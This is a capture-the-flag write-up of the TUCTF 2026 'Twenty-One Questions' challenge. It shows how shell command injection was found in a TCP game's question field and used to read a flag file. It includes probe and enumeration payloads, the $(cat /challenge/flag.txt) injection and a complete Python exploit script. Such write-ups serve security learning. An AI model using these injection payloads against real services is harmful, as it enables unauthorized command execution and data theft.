# Twenty-One Questions

**TUCTF 2026**

**Category:** Pwn  
**Challenge:** Twenty-One Questions  
**Author:** Adam Frye

### Overview

Twenty-One Questions exposed a line-oriented TCP game at `chal.tuctf.com:30007`. The challenge description framed it as a way to recover a key after a ransomware incident, but the service only supplied a question prompt and `Yes` or `No` answers. No executable or source archive was provided, so I investigated the remote process as a black box.

The important behavior was not the game's guessing logic. Question text was interpreted as shell syntax before being echoed back to the client. I confirmed command substitution with controlled inputs, located the flag file on the remote filesystem, and read it using a single injected question. The returned value was Base64-encoded; decoding it produced the accepted flag.

```text
Remote TCP question prompt
    → probe how submitted text is processed
    → demonstrate shell syntax interpretation
    → confirm command substitution with $(printf B)
    → enumerate the working directory and flag file
    → inject $(cat /challenge/flag.txt)
    → decode the echoed Base64 value
    → recover the flag
```

### Reconnaissance: a black-box TCP service

I connected to the supplied endpoint and received a simple text protocol:

```text
Join me for a game of 21 Questions. Can you guess what I'm thinking of? Ask away!
Question 1/21 >
```

Each submitted line was treated as a question and received an answer. During reconnaissance, I repeated the same guess five times in one connection:

```text
Question 1/21 > Is it Spawn?
The answer to "Is it Spawn?" is Yes.
Question 2/21 > Is it Spawn?
The answer to "Is it Spawn?" is Yes.
Question 3/21 > Is it Spawn?
The answer to "Is it Spawn?" is Yes.
Question 4/21 > Is it Spawn?
The answer to "Is it Spawn?" is No.
Question 5/21 > Is it Spawn?
The answer to "Is it Spawn?" is No.
```

I also submitted `The world has waited long enough!` at the final prompt. The service answered `No` and ended that game. The inconsistent responses did not reveal the intended guessing strategy, but they led me to investigate another property of the service: **the submitted question appeared inside the response**.

Because there was no binary to inspect locally, the analysis depended on deliberately chosen inputs and their observed output, rather than disassembly or source-level assumptions.

### Identifying the command-injection primitive

I started by looking for transformations in the echoed question. The service did not reproduce all punctuation literally:

```text
Input: A'+'B    → echoed as A+B
Input: A''B     → echoed as AB
```

These results were consistent with quote removal by a shell. To distinguish that possibility from ordinary text formatting, I tested command substitution and a command separator:

```text
Input: A$(printf B)  → echoed as AB
Input: A;printf B    → output split across lines as A and B
```

The `$(printf B)` test is the decisive evidence. `printf B` generates the character `B`, and the service incorporated that output into the echoed question. The semicolon test independently showed shell-command parsing rather than literal string handling.

This gave me a direct command-execution primitive in the **question field**. There was no need to complete the 21-question guessing game or satisfy its answer logic. The root cause visible from the service was that untrusted input reached a shell interpreter; without the server source, I did not attribute it to a particular shell API.

### Enumerating the remote environment

With substitution established, I inspected the current directory using the same input channel:

```text
$(pwd)
```

The service echoed `/challenge`. A follow-up request listed the directory:

```text
$(ls -la)
```

The relevant entries were:

```text
-r-xr-x--- 1 root app 1216 Dec 3 10:09 app.py
-r--r----- 1 root app   37 Dec 3 10:09 flag.txt
```

The listing identified `/challenge/flag.txt` as the next target. Its mode allowed reads by the owner and group `app`; the subsequent successful read confirmed that the service process had sufficient access. I did not need to determine the process's effective UID or GID.

### Reading the flag through the question field

I submitted the flag-file read as a question:

```text
$(cat /challenge/flag.txt)
```

The server returned:

```text
The answer to "VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9" is No.
```

The `No` was simply the game's answer to the substituted text. The important evidence was the Base64 string inside the quotes: the shell had replaced the original expression with the file's contents before the response was produced.

I decoded that exact value locally:

```bash
printf '%s' 'VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9' | base64 -d
```

Output:

```text
TUCTF{Yik3s!_Y0u_F0und_m3!}
```

### Exploit flow

1. Connect to the remote TCP service and wait for `Question 1/21 >`.
2. Confirm shell command substitution with a controlled `$(printf B)` question.
3. Use `$(pwd)` and `$(ls -la)` to locate the flag file in `/challenge`.
4. Submit `$(cat /challenge/flag.txt)` as a question.
5. Extract the Base64 text echoed in the service response and decode it locally.
6. Recover the accepted flag.

### Complete exploit

The successful file read used a Python socket client that waited for the service prompt, submitted the command-substitution payload, and printed the response. The script below consolidates that interaction with the Base64 decoding performed during the solve. It requires only Python 3's standard library and retains the original challenge endpoint.

```python
import base64
import re
import socket


def receive_until(sock, marker):
    data = bytearray()
    while marker not in data:
        chunk = sock.recv(4096)
        if not chunk:
            raise ConnectionError("The service closed the connection early")
        data.extend(chunk)
    return bytes(data)


with socket.create_connection(("chal.tuctf.com", 30007), timeout=15) as sock:
    sock.settimeout(15)
    receive_until(sock, b"Question 1/21 > ")
    sock.sendall(b"$(cat /challenge/flag.txt)\n")
    response = receive_until(sock, b"Question 2/21 > ").decode(
        "utf-8", errors="replace"
    )

match = re.search(r'The answer to "([A-Za-z0-9+/=]+)" is (?:Yes|No)\.', response)
if not match:
    raise ValueError(f"No Base64 value found in the response: {response!r}")

flag = base64.b64decode(match.group(1), validate=True).decode("utf-8")
print(flag)
```

The recorded response contained `VFVDVEZ7WWlrM3MhX1kwdV9GMHVuZF9tMyF9`; the decoder prints:

```text
TUCTF{Yik3s!_Y0u_F0und_m3!}
```

### Flag

```text
TUCTF{Yik3s!_Y0u_F0und_m3!}
```

### Takeaway

Twenty-One Questions was a good reminder that exploitation does not always require a complex payload. Sometimes, the harder part is recognizing where the actual vulnerability lies.

The challenge initially encouraged me to understand the guessing game's logic. However, the inconsistent answers and unexpected transformations in the echoed input shifted my attention toward how the service processed each question. Testing shell metacharacters and command substitution exposed the underlying command injection.

Once that behavior was understood, the final exploit was straightforward: a single injected question was enough to read the Base64-encoded flag.

What made this challenge interesting was the reasoning that preceded the exploit. Rather than building a sophisticated attack, I had to question the intended interaction, observe the service's behavior, and recognize that the input-processing mechanism mattered more than the game's rules.

**The lesson was simple: understanding what a program actually does is often more valuable than trying to solve what it appears to ask.**

The progression of tests mattered more than the size of the final payload. Quote handling suggested shell interpretation, `$(printf B)` confirmed execution, and directory enumeration identified a readable flag file. The final exploit needed only one injected question followed by Base64 decoding.

This solve reinforced a useful principle for black-box Pwn services: inspect how the process handles input before assuming the advertised protocol is the only attack surface. A simple text field becomes a code-execution boundary when its contents are interpreted as shell commands.
